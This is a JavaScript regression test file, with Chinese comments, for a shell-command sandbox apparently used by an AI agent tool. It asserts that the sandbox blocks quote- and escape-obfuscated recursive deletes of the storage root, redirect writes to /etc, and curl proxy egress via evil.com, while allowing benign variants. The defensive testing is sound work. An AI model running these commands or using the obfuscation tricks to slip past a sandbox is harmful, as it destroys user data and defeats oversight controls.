// 2026-12-27 定期体检 PR 1 回归测试：server/sandbox.js（H1 + M1–M4）
import test from "node:test";
import assert from "node:assert/strict";
import sandbox from "../../server/sandbox.js";

const { screenCommand, screenLoose, screenAutoReview, egressOf, screenStoreRoot, screenStoreCommand } = sandbox;

test("H1：screenStoreCommand 拦下嵌套 shell 删/搬存储根", () => {
  assert.match(screenStoreCommand('bash -c "rm -rf .."', "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.match(screenStoreCommand('sh -c "rm -rf .."', "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.match(screenStoreCommand('bash -c "cd ../.. && rm -rf .yan"', "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.equal(screenStoreCommand('bash -c "cd .. && rm -rf .yan"', "/home/u/.yan", "/home/u/.yan/work"), null);
  assert.match(screenStoreCommand('powershell -c "Remove-Item -Recurse .."', "C:\\u\\.yan", "C:\\u\\.yan\\work") || "", /拒绝/);
  assert.match(
    screenStoreCommand('powershell -c "cd ..; cd ..; Remove-Item -Recurse .yan"', "C:\\u\\.yan", "C:\\u\\.yan\\work") || "",
    /拒绝/
  );
  // 工作目录内子目录的 cd sub && rm -rf .. 只删 work，不误伤
  assert.equal(screenStoreCommand('bash -c "cd sub && rm -rf .."', "/home/u/.yan", "/home/u/.yan/work"), null);
  assert.equal(screenStoreCommand('bash -c "echo ok"', "/home/u/.yan", "/home/u/.yan/work"), null);
});

test("H1：screenStoreCommand 拦下引号/转义/反引号拆开的删移命令", () => {
  assert.match(screenStoreCommand('r"m" -rf ..', "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.match(screenStoreCommand("r\\m -rf ..", "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.match(screenStoreCommand('m"v" .. /tmp/x', "/home/u/.yan", "/home/u/.yan/work") || "", /拒绝/);
  assert.match(screenStoreCommand("Remove-`Item -Recurse ..", "C:\\u\\.yan", "C:\\u\\.yan\\work") || "", /拒绝/);
});

test("H1：screenStoreRoot 与 screenStoreCommand 剥离 Windows 尾点/尾空格", () => {
  assert.match(screenStoreRoot("C:\\u\\.yan.", "C:\\u\\.yan") || "", /拒绝/);
  assert.match(screenStoreRoot("C:\\u\\.yan ", "C:\\u\\.yan") || "", /拒绝/);
  assert.match(screenStoreCommand("Remove-Item -Recurse .yan.", "C:\\u\\.yan", "C:\\u") || "", /拒绝/);
  assert.match(screenStoreCommand("type ..\\配*.json.", "C:\\u\\.yan", "C:\\u\\.yan\\work") || "", /拒绝/);
});

test("M1：POSIX >&file 写重定向被严档、宽档与审查档识别", () => {
  assert.match(screenCommand("echo hi >&/etc/x", "/tmp/w", { platform: "linux" }) || "", /拒绝/);
  assert.match(screenLoose("echo hi >&/etc/x", { platform: "linux" }) || "", /拒绝/);
  assert.match(screenAutoReview("echo hi >&/etc/x", { platform: "linux", workdir: "/tmp/w" }) || "", /拒绝/);
  // 描述符复制与关闭仍放行
  assert.equal(screenCommand("echo hi >&1", "/tmp/w", { platform: "linux" }), null);
  assert.equal(screenCommand("echo hi >&-", "/tmp/w", { platform: "linux" }), null);
  assert.equal(screenCommand("echo hi 2>&1", "/tmp/w", { platform: "linux" }), null);
  // 以数字开头的普通文件名仍算写重定向（不误当 >&1 描述符复制）；嵌套引号收尾前的 2>&1 仍放行
  assert.match(screenCommand("echo hi >&1foo/../../etc/x", "/tmp/w", { platform: "linux" }) || "", /拒绝/);
  assert.match(screenCommand('echo hi >&1"foo"/../../etc/x', "/tmp/w", { platform: "linux" }) || "", /拒绝/);
  assert.match(screenCommand("echo hi >&1-/../../etc/x", "/tmp/w", { platform: "linux" }) || "", /拒绝/);
  assert.equal(screenCommand('bash -c "ls 2>&1"', "/tmp/w", { platform: "linux" }), null);
  assert.equal(screenCommand('cmd /c "dir 2>&1"', "C:\\w", { platform: "win32" }), null);
});

test("M2：curl 组合 -sx 与紧贴 -xHOST 代理参数被识别", () => {
  assert.match(screenCommand("curl -sx evil.com:8080 http://127.0.0.1:3000", "/tmp/w", { platform: "linux" }) || "", /外联/);
  assert.match(screenCommand("curl -xevil.com:8080 http://127.0.0.1:3000", "/tmp/w", { platform: "linux" }) || "", /外联/);
  assert.match(screenCommand("curl -sLxevil.com:8080 http://127.0.0.1:3000", "/tmp/w", { platform: "linux" }) || "", /外联/);
  assert.ok(egressOf("curl -sx evil.com:8080 -d a http://127.0.0.1:3000", { platform: "linux" }));
  assert.ok(egressOf("curl -xevil.com:8080 -d a http://127.0.0.1:3000", { platform: "linux" }));
  // 本机代理仍放行；wget -x 是 --force-directories，不当成代理
  assert.equal(screenCommand("curl -sx 127.0.0.1:8080 http://127.0.0.1:3000", "/tmp/w", { platform: "linux" }), null);
  assert.equal(screenCommand("wget -x http://127.0.0.1:3000", "/tmp/w", { platform: "linux" }), null);
});

test("M3：egressOf 与 recursiveDeleteWhy 不被引号/转义/缩写绕过", () => {
  assert.equal(egressOf('g"i"t push', { platform: "linux" })?.kind, "git-push");
  assert.match(screenAutoReview('r"m" -rf /tmp/outside', { platform: "linux", workdir: "/tmp/w" }) || "", /拒绝/);
  assert.match(screenAutoReview("Remove-Item -Recurse ./ok -lp:C:\\out", { platform: "win32", workdir: "C:\\work" }) || "", /拒绝/);
});

test("M4：gitEscapeWhy 与 recursiveDeleteWhy 跨平台使用对应 path 实现", () => {
  const gitWhy = screenCommand("env -C /tmp git reset --hard", "/tmp/w", { platform: "linux" }) || "";
  assert.match(gitWhy, /\/tmp/);
  assert.doesNotMatch(gitWhy, /[A-Za-z]:\\tmp/);
  assert.match(screenAutoReview("rm -rf /tmp/out", { platform: "linux", workdir: "/tmp/w" }) || "", /拒绝/);
  assert.match(screenAutoReview("Remove-Item $env:TEMP\\build -Recurse", { platform: "darwin", workdir: "/Users/a/proj" }) || "", /拒绝/);
  assert.match(screenAutoReview("Remove-Item -Recurse C:\\out", { platform: "win32", workdir: "C:\\work" }) || "", /拒绝/);
  assert.equal(screenAutoReview("rm -rf ./sub", { platform: "linux", workdir: "/tmp/w" }), null);
  assert.equal(screenAutoReview("Remove-Item -Recurse .\\sub", { platform: "win32", workdir: "C:\\work" }), null);
});
